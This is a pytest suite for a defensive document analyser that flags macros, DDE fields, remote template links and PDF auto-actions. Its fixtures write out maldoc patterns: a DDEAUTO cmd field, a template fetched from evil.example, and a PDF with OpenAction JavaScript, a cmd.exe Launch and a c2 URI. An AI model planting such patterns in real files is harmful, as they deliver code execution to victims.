"""
Tests for the dependency-free document inspector (PDF / OOXML / OLE / RTF).

The fixtures are built in ``tmp_path`` so no real document ever leaves the lab,
and the suite pins the §2.5 contract: document structural features are hints,
never a stand-alone verdict.
"""

import zipfile
from pathlib import Path

from corebytes.analysis.static.document_analyzer import DocumentAnalyzer
from corebytes.config.constants import OLE_MAGIC


def _write(path: Path, data: bytes) -> Path:
    """Write bytes to a path and return it."""
    path.write_bytes(data)
    return path


def _make_docx(
    path: Path,
    with_macro: bool = False,
    external: bool = False,
    dde: bool = False,
) -> Path:
    """Build a minimal OOXML package with optional macro/link/DDE markers."""
    document = b"<w:document><w:body/></w:document>"
    if dde:
        document = b"<w:document><w:fldSimple>DDEAUTO c:\\\\windows cmd</w:fldSimple></w:document>"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("word/document.xml", document)
        if with_macro:
            zf.writestr("word/vbaProject.bin", b"\x00macro\x00")
        if external:
            zf.writestr(
                "word/_rels/settings.xml.rels",
                '<Relationships><Relationship Id="r1" '
                'Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                'relationships/attachedTemplate" '
                'Target="http://evil.example/template.dotm" '
                'TargetMode="External"/></Relationships>',
            )
    return path


class TestDetectFormat:
    """Format sniffing from the leading bytes."""

    def test_detects_pdf_even_with_leading_bytes(self, tmp_path):
        """A PDF header a few bytes in is still recognised."""
        analyzer = DocumentAnalyzer()
        pdf = _write(tmp_path / "a.pdf", b"\xef\xbb\xbf%PDF-1.7\n%%EOF")
        assert analyzer.detect_format(pdf) == "pdf"

    def test_detects_ooxml(self, tmp_path):
        """A ZIP with Office parts is an OOXML document."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "a.docx")
        assert analyzer.detect_format(docx) == "ooxml"

    def test_plain_zip_is_not_a_document(self, tmp_path):
        """A ZIP without Office parts is not treated as a document."""
        analyzer = DocumentAnalyzer()
        z = tmp_path / "a.zip"
        with zipfile.ZipFile(z, "w") as zf:
            zf.writestr("hello.txt", "hi")
        assert analyzer.detect_format(z) is None

    def test_detects_ole_and_rtf(self, tmp_path):
        """Legacy OLE magic and the RTF header are recognised."""
        analyzer = DocumentAnalyzer()
        ole = _write(tmp_path / "a.doc", OLE_MAGIC + b"\x00" * 32)
        rtf = _write(tmp_path / "a.rtf", b"{\\rtf1 hello}")
        assert analyzer.detect_format(ole) == "ole"
        assert analyzer.detect_format(rtf) == "rtf"

    def test_non_document_returns_none(self, tmp_path):
        """A plain text file is not a document (fail closed upstream)."""
        analyzer = DocumentAnalyzer()
        txt = _write(tmp_path / "a.txt", b"just some text\n")
        assert analyzer.detect_format(txt) is None


class TestPdf:
    """PDF structural scan and IoC extraction."""

    def test_surfaces_actions_and_url(self, tmp_path):
        """Auto-action, embedded JS, launch and a carried URL are surfaced."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "m.pdf",
            b"%PDF-1.7\n1 0 obj<</OpenAction<</S /JavaScript "
            b"/JS (app.alert\\(1\\))>>>>endobj\n"
            b"2 0 obj<</Launch<</F (cmd.exe)>>>>endobj\n"
            b"3 0 obj<</URI (http://evil.example/c2)>>endobj\n%%EOF",
        )
        result = analyzer.analyze(pdf)
        markers = {m for m, _ in result["features"]}
        assert "/OpenAction" in markers
        assert "/JavaScript" in markers
        assert "/Launch" in markers
        # The carried C2 URL/host is surfaced as an IoC (the extractor may keep
        # the PDF string's closing paren; the host is what matters here).
        assert any("evil.example/c2" in u for u in result["iocs"].urls)
        assert "evil.example" in result["iocs"].domains

    def test_objstm_note(self, tmp_path):
        """Object streams produce an honest 'content may be hidden' note."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "o.pdf", b"%PDF-1.7\n4 0 obj<</Type /ObjStm>>endobj\n%%EOF"
        )
        result = analyzer.analyze(pdf)
        assert any("hidden" in n for n in result["notes"])

    def test_benign_pdf_has_no_features(self, tmp_path):
        """A plain PDF yields no suspicious features."""
        analyzer = DocumentAnalyzer()
        pdf = _write(
            tmp_path / "b.pdf", b"%PDF-1.7\n1 0 obj<</Type /Catalog>>endobj\n%%EOF"
        )
        result = analyzer.analyze(pdf)
        assert result["features"] == []


class TestOoxml:
    """OOXML macro / remote-link / DDE detection."""

    def test_macro_detected(self, tmp_path):
        """A vbaProject.bin member is reported as VBA macros."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "m.docx", with_macro=True)
        result = analyzer.analyze(docx)
        assert any(m == "VBA macros" for m, _ in result["features"])

    def test_external_target_and_dde(self, tmp_path):
        """A remote template link and a DDE field are surfaced."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "x.docx", external=True, dde=True)
        result = analyzer.analyze(docx)
        markers = {m for m, _ in result["features"]}
        assert "remote link" in markers
        assert "DDE field" in markers

    def test_clean_docx(self, tmp_path):
        """A plain document has no macro/link/DDE features."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "c.docx")
        result = analyzer.analyze(docx)
        assert result["features"] == []


class TestOleRtf:
    """Legacy OLE and RTF marker scans."""

    def test_ole_macro_low_confidence(self, tmp_path):
        """An OLE file carrying a VBA marker is flagged low-confidence."""
        analyzer = DocumentAnalyzer()
        ole = _write(tmp_path / "m.doc", OLE_MAGIC + b"\x00_VBA_PROJECT\x00Macros\x00")
        result = analyzer.analyze(ole)
        assert any("macros" in reason.lower() for _, reason in result["features"])
        assert any("oletools" in n for n in result["notes"])

    def test_rtf_objdata(self, tmp_path):
        """An RTF \\objdata marker is surfaced as an embedded-object vector."""
        analyzer = DocumentAnalyzer()
        rtf = _write(
            tmp_path / "m.rtf", b"{\\rtf1 \\object\\objemb\\objdata 0105000002}"
        )
        result = analyzer.analyze(rtf)
        assert any("obj" in m for m, _ in result["features"])


class TestPanels:
    """Engine-facing panel rendering."""

    def test_panel_for_document(self, tmp_path):
        """A recognised document renders exactly one engine-style panel."""
        analyzer = DocumentAnalyzer()
        docx = _make_docx(tmp_path / "m.docx", with_macro=True)
        panels = analyzer.finding_panels(analyzer.analyze(docx))
        assert len(panels) == 1 and isinstance(panels[0], list)
        assert "Document:" in panels[0][0]
        assert "VBA macros" in panels[0][0]

    def test_no_panel_for_non_document(self, tmp_path):
        """A non-document yields no panel."""
        analyzer = DocumentAnalyzer()
        txt = _write(tmp_path / "a.txt", b"nope")
        assert analyzer.finding_panels(analyzer.analyze(txt)) == []
